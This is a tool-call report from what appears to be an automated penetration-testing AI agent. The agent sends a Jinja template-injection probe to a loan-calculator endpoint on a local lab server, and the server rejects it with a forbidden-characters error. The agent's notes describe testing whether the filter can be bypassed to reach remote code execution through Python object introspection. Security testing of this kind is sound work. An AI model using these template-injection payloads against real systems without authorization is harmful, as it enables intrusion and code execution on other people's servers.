# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Call ID**: 3JD9NVgeFAfuQeR6uun1ysGd2tP

## Parameters

Parameter generation took **13.08s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%set a_b=7%}{%print(a_b*a_b)%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "no",
    "https": "auto"
  },
  "call_expectations": "~3s, if 200+49 then underscore passes filter (opens full RCE chain via __class__.__mro__.__subclasses__); if 400 forbidden then _ is truly blocked"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set a_b=7%}{%print(a_b*a_b)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (349 bytes):
GET /total_loan_payments?principal=%7B%25set+a_b%3D7%25%7D%7B%25print%28a_b%2Aa_b%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 125ns, connect: 432.827µs, server: 2.037793ms, total: 2.90828ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-1440773435.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 03:45:51 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
